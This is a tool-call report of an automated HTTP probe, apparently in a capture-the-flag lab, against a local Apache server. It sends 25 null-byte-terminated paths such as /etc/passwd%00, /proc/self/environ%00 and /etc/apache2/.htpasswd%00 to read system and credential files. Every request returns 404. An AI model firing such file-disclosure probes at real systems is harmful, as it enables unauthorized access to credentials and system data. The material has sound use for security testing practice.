# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-7
- **Identifier**: null_byte_directory_and_userdi
- **Call ID**: 3Ix0EMmPFi2UpaxmUm1pzKju5ue

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32829
concurrent: 10
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    |%00
    /~root%00
    /~flag%00
    /~admin%00
    /~www%00
    /..%00
    /index%00
    /secret%00
    /data%00
    /private%00
    /hidden%00
    /ctf%00
    /flag/..%00
    /uploads%00
    /tmp%00
    /var%00
    /home%00
    /root%00
    /proc%00
    /proc/self/cmdline%00
    /proc/self/environ%00
    /etc/passwd%00
    /etc/apache2/.htpasswd%00
    /var/www/html/.htaccess%00
    /var/www/html/flag%00
redirect-times: 0
timeout: 5
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 25
[info] Concurrency: 10, Delay: 0.00s, Timeout: 5s
[info] Starting concurrent batch requests...
[info] [10/25] /private%00 -> Status: 404, Size: 283 bytes
[info] [4/25] /~admin%00 -> Status: 404, Size: 282 bytes
[info] [2/25] /~root%00 -> Status: 404, Size: 281 bytes
[info] [1/25] |%00 -> Status: 404, Size: 277 bytes
[info] [5/25] /~www%00 -> Status: 404, Size: 280 bytes
[info] [8/25] /secret%00 -> Status: 404, Size: 282 bytes
[info] [3/25] /~flag%00 -> Status: 404, Size: 281 bytes
[info] [7/25] /index%00 -> Status: 404, Size: 281 bytes
[info] [9/25] /data%00 -> Status: 404, Size: 280 bytes
[info] [6/25] /..%00 -> Status: 404, Size: 278 bytes
[info] [11/25] /hidden%00 -> Status: 404, Size: 282 bytes
[info] [12/25] /ctf%00 -> Status: 404, Size: 279 bytes
[info] [13/25] /flag/..%00 -> Status: 404, Size: 283 bytes
[info] [14/25] /uploads%00 -> Status: 404, Size: 283 bytes
[info] [15/25] /tmp%00 -> Status: 404, Size: 279 bytes
[info] [16/25] /var%00 -> Status: 404, Size: 279 bytes
[info] [17/25] /home%00 -> Status: 404, Size: 280 bytes
[info] [18/25] /root%00 -> Status: 404, Size: 280 bytes
[info] [19/25] /proc%00 -> Status: 404, Size: 280 bytes
[info] [20/25] /proc/self/cmdline%00 -> Status: 404, Size: 293 bytes
[info] [21/25] /proc/self/environ%00 -> Status: 404, Size: 293 bytes
[info] [22/25] /etc/passwd%00 -> Status: 404, Size: 286 bytes
[info] [24/25] /var/www/html/.htaccess%00 -> Status: 404, Size: 298 bytes
[info] [23/25] /etc/apache2/.htpasswd%00 -> Status: 404, Size: 297 bytes
[info] [25/25] /var/www/html/flag%00 -> Status: 404, Size: 293 bytes
[info] === Batch Request Summary ===
[info] Total: 25, Success: 25, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1788870933.txt
[info] === Batch HTTP Request Results ===
Total Requests: 25
Successful: 25
Filtered: 0
Errors: 0

--- Request #10 ---
Path: /private%00
Status: 404
Size: 283 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 283

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /private was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #4 ---
Path: /~admin%00
Status: 404
Size: 282 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 282

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /~admin was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #2 ---
Path: /~root%00
Status: 404
Size: 281 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 281

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /~root was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #1 ---
Path: |%00
Status: 404
Size: 277 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 277

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /| was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #5 ---
Path: /~www%00
Status: 404
Size: 280 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 280

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /~www was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #8 ---
Path: /secret%00
Status: 404
Size: 282 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 282

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /secret was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #3 ---
Path: /~flag%00
Status: 404
Size: 281 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 281

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /~flag was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #7 ---
Path: /index%00
Status: 404
Size: 281 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 281

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /index was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #9 ---
Path: /data%00
Status: 404
Size: 280 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 280

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /data was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #6 ---
Path: /..%00
Status: 404
Size: 278 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 278

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /.. was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #11 ---
Path: /hidden%00
Status: 404
Size: 282 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 282

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /hidden was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #12 ---
Path: /ctf%00
Status: 404
Size: 279 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 279

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /ctf was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #13 ---
Path: /flag/..%00
Status: 404
Size: 283 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 283

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /flag/.. was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #14 ---
Path: /uploads%00
Status: 404
Size: 283 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 283

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /uploads was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #15 ---
Path: /tmp%00
Status: 404
Size: 279 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 279

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /tmp was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #16 ---
Path: /var%00
Status: 404
Size: 279 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 279

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /var was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #17 ---
Path: /home%00
Status: 404
Size: 280 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 280

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /home was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #18 ---
Path: /root%00
Status: 404
Size: 280 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 280

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /root was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #19 ---
Path: /proc%00
Status: 404
Size: 280 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 280

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /proc was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #20 ---
Path: /proc/self/cmdline%00
Status: 404
Size: 293 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 293

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /proc/self/cmdline was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #21 ---
Path: /proc/self/environ%00
Status: 404
Size: 293 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 293

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /proc/self/environ was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #22 ---
Path: /etc/passwd%00
Status: 404
Size: 286 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 286

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /etc/passwd was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #24 ---
Path: /var/www/html/.htaccess%00
Status: 404
Size: 298 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 298

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /var/www/html/.htaccess was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #23 ---
Path: /etc/apache2/.htpasswd%00
Status: 404
Size: 297 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 297

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /etc/apache2/.htpasswd was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>


--- Request #25 ---
Path: /var/www/html/flag%00
Status: 404
Size: 293 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 10:33:19 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 293

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /var/www/html/flag was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32829</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 10     /private%00                                        404      283       
[info] 4      /~admin%00                                         404      282       
[info] 2      /~root%00                                          404      281       
[info] 1      |%00                                               404      277       
[info] 5      /~www%00                                           404      280       
[info] 8      /secret%00                                         404      282       
[info] 3      /~flag%00                                          404      281       
[info] 7      /index%00                                          404      281       
[info] 9      /data%00                                           404      280       
[info] 6      /..%00                                             404      278       
[info] 11     /hidden%00                                         404      282       
[info] 12     /ctf%00                                            404      279       
[info] 13     /flag/..%00                                        404      283       
[info] 14     /uploads%00                                        404      283       
[info] 15     /tmp%00                                            404      279       
[info] 16     /var%00                                            404      279       
[info] 17     /home%00                                           404      280       
[info] 18     /root%00                                           404      280       
[info] 19     /proc%00                                           404      280       
[info] 20     /proc/self/cmdline%00                              404      293       
[info] 21     /proc/self/environ%00                              404      293       
[info] 22     /etc/passwd%00                                     404      286       
[info] 24     /var/www/html/.htaccess%00                         404      298       
[info] 23     /etc/apache2/.htpasswd%00                          404      297       
[info] 25     /var/www/html/flag%00                              404      293       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
